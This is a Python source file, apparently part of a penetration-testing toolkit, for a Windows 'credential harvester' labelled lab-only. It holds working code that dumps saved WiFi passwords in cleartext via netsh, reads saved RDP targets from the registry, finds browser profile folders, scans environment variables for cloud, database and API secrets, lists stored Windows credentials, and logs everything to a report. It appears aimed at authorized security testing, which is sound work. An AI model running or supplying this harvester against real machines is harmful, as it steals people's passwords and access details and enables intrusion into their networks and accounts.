# =============================================
# CREDENTIAL HARVESTER (LAB ONLY)
# Extract saved credentials for testing
# For authorized engagements only
# =============================================

import os
import sys
import subprocess
import json

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", ".."))

from core.pentest_logger import PentestLogger


def run_cmd(cmd, timeout=30):
    try:
        result = subprocess.run(
            cmd, shell=True, capture_output=True, text=True, timeout=timeout
        )
        return result.stdout.strip()
    except Exception:
        return ""


def get_wifi_passwords():
    """Extract saved WiFi passwords."""
    profiles = []
    output = run_cmd("netsh wlan show profiles")
    if not output:
        return profiles

    for line in output.split("\n"):
        if "All User Profile" in line:
            profile_name = line.split(":")[-1].strip()
            if profile_name:
                detail = run_cmd(f'netsh wlan show profile name="{profile_name}" key=clear')
                password = ""
                for dline in detail.split("\n"):
                    if "Key Content" in dline:
                        password = dline.split(":")[-1].strip()
                profiles.append({
                    "ssid": profile_name,
                    "password": password if password else "N/A",
                })
    return profiles


def get_saved_rdp_connections():
    """Check for saved RDP connections."""
    findings = []
    reg_output = run_cmd(
        r'reg query "HKCU\Software\Microsoft\Terminal Server Client\Default" 2>nul'
    )
    if reg_output:
        for line in reg_output.split("\n"):
            if "MRU" in line:
                parts = line.split()
                if len(parts) >= 3:
                    findings.append({"type": "Recent RDP", "target": parts[-1]})

    servers_output = run_cmd(
        r'reg query "HKCU\Software\Microsoft\Terminal Server Client\Servers" 2>nul'
    )
    if servers_output:
        findings.append({"type": "Saved Servers", "data": servers_output[:500]})

    return findings


def get_browser_history():
    """Check for browser data locations (doesn't decrypt, just finds paths)."""
    findings = []
    browsers = {
        "Chrome": os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data"),
        "Edge": os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
        "Firefox": os.path.expandvars(r"%APPDATA%\Mozilla\Firefox\Profiles"),
    }
    for name, path in browsers.items():
        if os.path.exists(path):
            size = sum(
                os.path.getsize(os.path.join(dp, f))
                for dp, dn, fn in os.walk(path)
                for f in fn
            ) // (1024 * 1024)
            findings.append({"browser": name, "path": path, "size_mb": size})
    return findings


def get_environment_secrets():
    """Check environment variables for potential secrets."""
    findings = []
    sensitive_keys = [
        "AWS_SECRET_ACCESS_KEY", "AWS_ACCESS_KEY_ID",
        "AZURE_CLIENT_SECRET", "AZURE_TENANT_ID",
        "DATABASE_URL", "DB_PASSWORD",
        "API_KEY", "API_SECRET",
        "TOKEN", "SECRET",
    ]
    for key in sensitive_keys:
        value = os.environ.get(key)
        if value:
            masked = value[:4] + "*" * (len(value) - 4) if len(value) > 4 else "****"
            findings.append({"key": key, "masked_value": masked})
    return findings


def get_saved_credentials():
    """List saved Windows credentials (names only, not passwords)."""
    output = run_cmd("cmdkey /list")
    creds = []
    if output:
        for line in output.split("\n"):
            if "Target:" in line:
                target = line.split(":", 1)[-1].strip()
                creds.append(target)
    return creds


def run_full_harvest():
    logger = PentestLogger("credential_harvest")

    print("""
    ╔══════════════════════════════════════════╗
    ║     CREDENTIAL HARVESTER (LAB ONLY)       ║
    ║     Authorized Testing Only               ║
    ╚══════════════════════════════════════════╝
    """)

    logger.warning("This tool extracts LAB credentials only. Use responsibly.")

    report = {}

    logger.info("Extracting WiFi passwords...")
    wifi = get_wifi_passwords()
    for w in wifi:
        logger.finding(f"WiFi: {w['ssid']} | Password: {w['password']}")
    report["wifi"] = wifi

    logger.info("Checking saved RDP connections...")
    rdp = get_saved_rdp_connections()
    for r in rdp:
        logger.finding(f"RDP: {r}")
    report["rdp"] = rdp

    logger.info("Checking browser data...")
    browsers = get_browser_history()
    for b in browsers:
        logger.info(f"Browser: {b['browser']} ({b['size_mb']}MB) at {b['path']}")
    report["browsers"] = browsers

    logger.info("Checking environment secrets...")
    env_secrets = get_environment_secrets()
    for e in env_secrets:
        logger.finding(f"Env: {e['key']} = {e['masked_value']}")
    report["env_secrets"] = env_secrets

    logger.info("Checking saved Windows credentials...")
    creds = get_saved_credentials()
    for c in creds:
        logger.finding(f"Credential: {c}")
    report["saved_creds"] = creds

    logger.save_report(report)
    return report


def interactive_mode():
    print("""
    ╔══════════════════════════════════════════╗
    ║     CREDENTIAL HARVESTER (LAB ONLY)       ║
    ╚══════════════════════════════════════════╝
    """)

    print("  [1] Full credential harvest")
    print("  [2] WiFi passwords only")
    print("  [3] RDP connections only")
    print("  [4] Environment secrets only")
    print("  [0] Back")

    choice = input("\n  Select: ").strip()

    if choice == "1":
        run_full_harvest()
    elif choice == "2":
        logger = PentestLogger("wifi_creds")
        wifi = get_wifi_passwords()
        for w in wifi:
            logger.finding(f"WiFi: {w['ssid']} | Password: {w['password']}")
        logger.save_report({"wifi": wifi})
    elif choice == "3":
        logger = PentestLogger("rdp_creds")
        rdp = get_saved_rdp_connections()
        for r in rdp:
            logger.finding(f"RDP: {r}")
        logger.save_report({"rdp": rdp})
    elif choice == "4":
        logger = PentestLogger("env_secrets")
        secrets = get_environment_secrets()
        for s in secrets:
            logger.finding(f"Env: {s['key']} = {s['masked_value']}")
        logger.save_report({"env_secrets": secrets})


if __name__ == "__main__":
    interactive_mode()
